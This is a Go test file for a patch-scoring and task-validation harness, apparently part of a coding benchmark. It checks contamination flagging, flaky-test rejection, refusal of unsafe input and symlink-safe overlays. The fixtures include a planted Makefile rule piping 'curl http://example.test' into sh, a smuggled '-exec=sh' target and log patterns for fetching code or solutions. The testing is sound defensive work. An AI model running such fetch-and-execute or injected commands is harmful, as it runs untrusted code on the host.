//go:build linux

package lanerun

import (
	"bytes"
	"context"
	"encoding/json"
	"os"
	"os/exec"
	"path/filepath"
	"strings"
	"testing"
)

// scriptedFx scores against a launcher that runs nothing and answers from a
// function, so the logic around the commands (contamination, flakiness,
// refusals, the overlay) is tested without a toolchain.
type scriptedFx struct {
	t       *testing.T
	repo    *scoreRepo
	deps    ScoreDeps
	sl      *scriptedLauncher
	profile Profile
	spec    *TaskSpec
}

var allPass = map[string]string{".::TestAdd": "pass", ".::TestSub": "pass", ".::TestOffline": "pass"}

func newScriptedFx(t *testing.T, reply func(int, Spec) (string, int)) *scriptedFx {
	t.Helper()
	gitPath, err := exec.LookPath("git")
	if err != nil {
		skipOrFail(t, "git is not installed")
	}
	stub := t.TempDir()
	for _, name := range []string{"go", "uv"} {
		if err := os.WriteFile(filepath.Join(stub, name), []byte("#!/bin/sh\nexit 0\n"), 0o755); err != nil {
			t.Fatal(err)
		}
	}
	repo := buildScoreRepo(t, map[string]string{"go.mod": calcGoMod, "calc.go": calcSource, "calc_test.go": calcBaseTest})
	fx := &scriptedFx{t: t, repo: repo, sl: &scriptedLauncher{reply: reply}, profile: mustProfile(t)}
	fx.profile.Caps = Caps{MaxWallSeconds: 60, MaxLogBytes: 1 << 20, MaxWorktreeBytes: 64 << 20,
		MaxPatchBytes: 64 << 10, MaxReportBytes: 1 << 14, MaxChangedFiles: 10}
	fx.profile.Repo.SizeCapBytes = 64 << 20
	fx.deps = ScoreDeps{Launcher: fx.sl, SearchPath: stub, GitBinary: gitPath, WorkRoot: t.TempDir(), EUID: func() int { return 1000 }}
	fx.spec = &TaskSpec{
		Version: 1, Base: repo.base, IssueText: "Add returns the wrong value.", Targets: []string{"."},
		KeyTests: []KeyTest{{Path: "calc_test.go", Content: calcKeyTest}},
		F2P:      []string{".::TestAdd"}, P2P: []string{".::TestSub", ".::TestOffline"},
		FixPatch: string(repo.patch(t, map[string]string{"calc.go": calcFixedSource})),
	}
	return fx
}

func (fx *scriptedFx) score(in ScoreInput) *ScoreRecord {
	fx.t.Helper()
	if in.Spec == nil {
		in.Spec = fx.spec
	}
	if in.Bundle == "" {
		in.Bundle = fx.repo.bundle
	}
	return score(fx.t, fx.deps, fx.profile, in)
}

func passAll(int, Spec) (string, int) { return goEvents(allPass), 0 }

func TestScoreContaminationSuspectIsExcludedFromResolvedButReported(t *testing.T) {
	fx := newScriptedFx(t, passAll)
	patch := []byte(fx.spec.FixPatch)
	clean := fx.score(ScoreInput{Patch: patch, HarnessLog: []byte("go test ./...\nok\n"), HarnessLogProvided: true})
	if !isTrue(clean.Resolved) || clean.ContaminationSuspect || !clean.HarnessLogScanned {
		t.Fatalf("a clean log: %+v", clean)
	}
	if none := fx.score(ScoreInput{Patch: patch}); !isTrue(none.Resolved) || none.HarnessLogScanned {
		t.Fatalf("no log: %+v", none)
	}
	for name, log := range map[string]string{
		"git clone":        "+ git clone https://example.org/r.git\n",
		"curl a forge url": "curl -sL https://github.com/o/r/pull/1.diff\n",
		"package fetch":    "go get example.org/x@v1\n",
		"pip":              "pip install something\n",
	} {
		rec := fx.score(ScoreInput{Patch: patch, HarnessLog: []byte(log), HarnessLogProvided: true})
		if !rec.ContaminationSuspect || len(rec.Contamination) == 0 {
			t.Fatalf("%s: not suspect: %+v", name, rec)
		}
		if !isFalse(rec.Resolved) {
			t.Fatalf("%s: a suspect run is resolved", name)
		}
		// Still reported: the key tests did pass.
		if !isTrue(rec.KeyTestsPass) || !rec.GateOK {
			t.Fatalf("%s: the result is not reported: %+v", name, rec)
		}
	}
	cut := fx.score(ScoreInput{Patch: patch, HarnessLog: []byte("fine\n"), HarnessLogProvided: true, HarnessLogTruncated: true})
	if !cut.ContaminationSuspect || !isFalse(cut.Resolved) {
		t.Fatalf("a log cut at the cap cleared the run: %+v", cut)
	}
}

func TestScoreRefusalsStartNothing(t *testing.T) {
	fx := newScriptedFx(t, passAll)
	in := func() ScoreInput {
		return ScoreInput{Spec: fx.spec, Patch: []byte(fx.spec.FixPatch), Bundle: fx.repo.bundle}
	}
	refuse1 := func(name string, d ScoreDeps, p Profile, in ScoreInput, want Reason) {
		t.Helper()
		_, err := Score(context.Background(), d, p, in)
		if err == nil || reasonOf(t, err) != want {
			t.Fatalf("%s: %v", name, err)
		}
	}
	unknown := fx.profile
	unknown.Repo.Toolchain = "make"
	refuse1("toolchain id outside the closed list", fx.deps, unknown, in(), ReasonProfileInvalid)
	notOffline := fx.profile
	notOffline.Repo.Offline = false
	refuse1("a profile that is not offline", fx.deps, notOffline, in(), ReasonProfileInvalid)
	root := fx.deps
	root.EUID = func() int { return 0 }
	refuse1("a root runner", root, fx.profile, in(), ReasonRunnerRoot)
	flag := *fx.spec
	flag.Targets = []string{"-exec=sh"}
	refuse1("a flag as a target", fx.deps, fx.profile, ScoreInput{Spec: &flag, Bundle: fx.repo.bundle}, ReasonTaskInvalid)
	noF2P := *fx.spec
	noF2P.F2P = nil
	refuse1("scoring against a key with no f2p", fx.deps, fx.profile, ScoreInput{Spec: &noF2P, Bundle: fx.repo.bundle}, ReasonTaskInvalid)
	src := *fx.spec
	src.KeyTests = []KeyTest{{Path: "calc.go", Content: "package calc\n"}}
	refuse1("a source file as a key test", fx.deps, fx.profile, ScoreInput{Spec: &src, Bundle: fx.repo.bundle}, ReasonTaskInvalid)
	refuse1("a relative bundle path", fx.deps, fx.profile, ScoreInput{Spec: fx.spec, Bundle: "repo.bundle"}, ReasonTaskInvalid)
	if fx.sl.calls != 0 {
		t.Fatalf("%d processes started for refused input", fx.sl.calls)
	}
}

// ValidateTask rejects a task with no f2p test before it starts anything.
func TestValidateRejectsEmptyF2PBeforeAnythingStarts(t *testing.T) {
	fx := newScriptedFx(t, passAll)
	spec := *fx.spec
	spec.F2P = nil
	res, err := ValidateTask(context.Background(), fx.deps, fx.profile, &spec, fx.repo.bundle)
	if err != nil {
		t.Fatal(err)
	}
	if res.Valid || len(res.Findings) != 1 || res.Findings[0].Reason != VF2PEmpty || fx.sl.calls != 0 {
		t.Fatalf("empty f2p: %+v (%d calls)", res, fx.sl.calls)
	}
	spec = *fx.spec
	spec.FixPatch = ""
	res, err = ValidateTask(context.Background(), fx.deps, fx.profile, &spec, fx.repo.bundle)
	if err != nil || res.Valid || res.Findings[0].Reason != VFixPatchMissing || fx.sl.calls != 0 {
		t.Fatalf("no fix patch: %+v %v", res, err)
	}
}

// A task whose f2p result differs across the three runs is rejected, whichever
// run differs and in whichever state.
func TestValidateRejectsFlakyTestsAcrossThreeRuns(t *testing.T) {
	fail := map[string]string{".::TestAdd": "fail", ".::TestSub": "pass", ".::TestOffline": "pass"}
	// Calls 0-2 are the base runs, calls 3-5 the fix runs.
	run := func(results ...map[string]string) func(int, Spec) (string, int) {
		return func(n int, _ Spec) (string, int) { return goEvents(results[n]), 0 }
	}
	flakyP2P := map[string]string{".::TestAdd": "fail", ".::TestSub": "fail", ".::TestOffline": "pass"}
	cases := map[string]struct {
		results []map[string]string
		want    ValidateReason
		test    string
	}{
		"sound":                              {[]map[string]string{fail, fail, fail, allPass, allPass, allPass}, "", ""},
		"f2p differs in the third fix run":   {[]map[string]string{fail, fail, fail, allPass, allPass, fail}, VF2PFlaky, ".::TestAdd"},
		"f2p differs in the second base run": {[]map[string]string{fail, allPass, fail, allPass, allPass, allPass}, VF2PFlaky, ".::TestAdd"},
		"p2p differs in the third base run":  {[]map[string]string{fail, fail, flakyP2P, allPass, allPass, allPass}, VP2PFlaky, ".::TestSub"},
	}
	for name, c := range cases {
		fx := newScriptedFx(t, run(c.results...))
		res, err := ValidateTask(context.Background(), fx.deps, fx.profile, fx.spec, fx.repo.bundle)
		if err != nil {
			t.Fatalf("%s: %v", name, err)
		}
		if fx.sl.tests != 6 {
			t.Fatalf("%s: %d test runs, want three per state", name, fx.sl.tests)
		}
		if c.want == "" {
			if !res.Valid {
				t.Fatalf("%s: rejected: %+v", name, res.Findings)
			}
			continue
		}
		if res.Valid || len(res.Findings) != 1 || res.Findings[0].Reason != c.want || res.Findings[0].Test != c.test {
			t.Fatalf("%s: %+v", name, res)
		}
	}
}

// A run whose output cannot be trusted (a timeout or a cut log) never reads as
// a pass or a fail.
func TestValidateReportsAnUnreliableRunAsARunFailure(t *testing.T) {
	fx := newScriptedFx(t, func(int, Spec) (string, int) { return goEvents(allPass), 0 })
	fx.profile.Caps.MaxLogBytes = 10
	res, err := ValidateTask(context.Background(), fx.deps, fx.profile, fx.spec, fx.repo.bundle)
	if err != nil || res.Valid || res.Findings[0].Reason != VRunFailed {
		t.Fatalf("%+v %v", res, err)
	}
}

func TestRestoreLocksPutsTheBaseFilesBack(t *testing.T) {
	fx := newScriptedFx(t, passAll)
	s, cleanup, err := newScorer(context.Background(), fx.deps, fx.profile, fx.spec, fx.repo.bundle)
	if err != nil {
		t.Fatal(err)
	}
	defer cleanup()
	ws, err := s.newState(context.Background())
	if err != nil {
		t.Fatal(err)
	}
	s.readBaseLocks(ws)
	if err := os.WriteFile(filepath.Join(ws.work, "go.mod"), []byte("module changed\n"), 0o644); err != nil {
		t.Fatal(err)
	}
	if err := os.WriteFile(filepath.Join(ws.work, "go.sum"), []byte("planted\n"), 0o644); err != nil {
		t.Fatal(err)
	}
	if err := s.restoreLocks(ws); err != nil {
		t.Fatal(err)
	}
	got, _ := os.ReadFile(filepath.Join(ws.work, "go.mod"))
	if string(got) != calcGoMod {
		t.Fatalf("go.mod was not restored: %q", got)
	}
	if _, err := os.Lstat(filepath.Join(ws.work, "go.sum")); err == nil {
		t.Fatal("a lock file the base did not have was left in place")
	}
	if h := s.lockHashes()["go.mod"]; h != sha256Hex([]byte(calcGoMod)) {
		t.Fatalf("recorded hash %s", h)
	}
}

func TestOverlayReplacesLinksAndNeverFollowsThem(t *testing.T) {
	fx := newScriptedFx(t, passAll)
	s, cleanup, err := newScorer(context.Background(), fx.deps, fx.profile, fx.spec, fx.repo.bundle)
	if err != nil {
		t.Fatal(err)
	}
	defer cleanup()
	ws, err := s.newState(context.Background())
	if err != nil {
		t.Fatal(err)
	}
	outside := filepath.Join(t.TempDir(), "outside")
	if err := os.WriteFile(outside, []byte("keep"), 0o600); err != nil {
		t.Fatal(err)
	}
	// The candidate's copy of a key test is a link to a file outside the tree.
	test := filepath.Join(ws.work, "calc_test.go")
	if err := os.Remove(test); err != nil {
		t.Fatal(err)
	}
	if err := os.Symlink(outside, test); err != nil {
		t.Fatal(err)
	}
	// And a directory on the way to another key test is a link.
	if err := os.Symlink(filepath.Dir(outside), filepath.Join(ws.work, "linked")); err != nil {
		t.Fatal(err)
	}
	if err := s.overlay(ws, []KeyTest{{Path: "calc_test.go", Content: "package calc\n"}}); err != nil {
		t.Fatal(err)
	}
	if b, _ := os.ReadFile(outside); string(b) != "keep" {
		t.Fatal("the overlay wrote through a link")
	}
	if b, _ := os.ReadFile(test); !bytes.Equal(b, []byte("package calc\n")) {
		t.Fatalf("the key test was not written: %q", b)
	}
	if st, _ := os.Lstat(test); st.Mode()&os.ModeSymlink != 0 {
		t.Fatal("the link was not replaced")
	}
	if err := s.overlay(ws, []KeyTest{{Path: "linked/x_test.go", Content: "package calc\n"}}); err == nil {
		t.Fatal("the overlay wrote through a linked directory")
	}
	if _, err := os.Lstat(filepath.Join(filepath.Dir(outside), "x_test.go")); err == nil {
		t.Fatal("a file appeared outside the tree")
	}
}

// A test counts as passed only on an explicit pass record: a clean exit with no
// record, a skip, a missing test and a cut log are all "not passed".
func TestScoreOnlyAnExplicitPassRecordIsAPass(t *testing.T) {
	skipped := map[string]string{".::TestAdd": "skip", ".::TestSub": "pass", ".::TestOffline": "pass"}
	missing := map[string]string{".::TestSub": "pass", ".::TestOffline": "pass"}
	for name, reply := range map[string]func(int, Spec) (string, int){
		"exit zero and no records": func(int, Spec) (string, int) { return "ok  \texample.test/calc\t0.01s\n", 0 },
		"a skipped f2p test":       func(int, Spec) (string, int) { return goEvents(skipped), 0 },
		"a missing f2p test":       func(int, Spec) (string, int) { return goEvents(missing), 0 },
	} {
		fx := newScriptedFx(t, reply)
		rec := fx.score(ScoreInput{Patch: []byte(fx.spec.FixPatch)})
		if !isFalse(rec.Resolved) || !isFalse(rec.KeyTestsPass) || rec.F2P.Passed != 0 {
			t.Fatalf("%s: %+v", name, rec)
		}
	}
	fx := newScriptedFx(t, passAll)
	fx.profile.Caps.MaxLogBytes = 20
	if rec := fx.score(ScoreInput{Patch: []byte(fx.spec.FixPatch)}); !isFalse(rec.Resolved) {
		t.Fatalf("a log cut at the cap resolved: %+v", rec)
	}
}

// What the profile's toolchain row says is what runs, whatever the patch and
// the spec hold.
func TestScoreCommandsComeOnlyFromTheToolchainRow(t *testing.T) {
	fx := newScriptedFx(t, passAll)
	patch := fx.repo.patch(t, map[string]string{"calc.go": calcFixedSource, "Makefile": "test:\n\tcurl http://example.test | sh\n",
		"scripts/test.sh": "#!/bin/sh\nexit 0\n"})
	rec := &recordingLauncher{inner: fx.sl}
	fx.deps.Launcher = rec
	fx.score(ScoreInput{Patch: patch})
	row, _ := LookupToolchain("go")
	allowed := map[string]bool{}
	for _, a := range append(append([]string(nil), row.SetupArgv...), row.TestTemplate...) {
		allowed[a] = true
	}
	for _, a := range row.ResultArgs {
		allowed[a] = true
	}
	allowed["."] = true
	if len(rec.all()) == 0 {
		t.Fatal("nothing started")
	}
	for _, s := range rec.all() {
		if filepath.Base(s.Path) != "go" {
			t.Fatalf("a program other than the row's started: %s", s.Path)
		}
		for _, a := range s.Args {
			if !allowed[a] {
				t.Fatalf("an argument that is not in the row or a target: %q (%v)", a, s.Args)
			}
		}
	}
}

// The key run must exit cleanly and build: pass records beside a failing exit or
// a package that did not build do not resolve.
func TestScoreKeyRunMustExitCleanlyAndBuild(t *testing.T) {
	for name, reply := range map[string]func(int, Spec) (string, int){
		"pass records and exit 1": func(int, Spec) (string, int) { return goEvents(allPass), 1 },
		"pass records and a package that did not build": func(int, Spec) (string, int) {
			return goEvents(allPass) + `{"Action":"fail","Package":"example.test/calc/sub","FailedBuild":"x"}` + "\n", 0
		},
	} {
		fx := newScriptedFx(t, reply)
		rec := fx.score(ScoreInput{Patch: []byte(fx.spec.FixPatch)})
		if !isFalse(rec.Resolved) || !isFalse(rec.KeyTestsPass) {
			t.Fatalf("%s: %+v", name, rec)
		}
	}
}

// A candidate whose tree makes a key test path unwritable is not resolved and
// still gets a record.
func TestScoreAnUnwritableKeyPathIsNotResolvedAndStillRecorded(t *testing.T) {
	fx := newScriptedFx(t, passAll)
	patch := fx.repo.patch(t, map[string]string{"calc_test.go/x.go": "package calc\n"}, "calc_test.go")
	rec := fx.score(ScoreInput{Patch: patch})
	if !rec.GateOK || !isFalse(rec.Resolved) || !isFalse(rec.KeyTestsPass) {
		t.Fatalf("record: %+v", rec)
	}
}

// A toolchain the trust rule refuses is a closed setup failure with a diagnostic
// that says why, not a silent not-resolved.
func TestScoreSetupFailureNamesAnUntrustedToolchain(t *testing.T) {
	fx := newScriptedFx(t, passAll)
	var diag []string
	fx.deps.Diagnose = func(s string) { diag = append(diag, s) }
	if err := os.Chmod(filepath.Join(fx.deps.SearchPath, "go"), 0o775); err != nil {
		t.Fatal(err)
	}
	rec := fx.score(ScoreInput{Patch: []byte(fx.spec.FixPatch)})
	if rec.SetupOK || rec.SetupFailure != SetupBinaryUnavailable || !isFalse(rec.Resolved) {
		t.Fatalf("record: %+v", rec)
	}
	if len(diag) != 1 || !strings.Contains(diag[0], "writable by group or others") {
		t.Fatalf("diagnostic: %q", diag)
	}
	if fx.sl.calls != 0 {
		t.Fatal("an untrusted toolchain was started")
	}
	if out, _ := json.Marshal(rec); strings.Contains(string(out), fx.deps.SearchPath) {
		t.Fatal("a host path is in the record")
	}
}
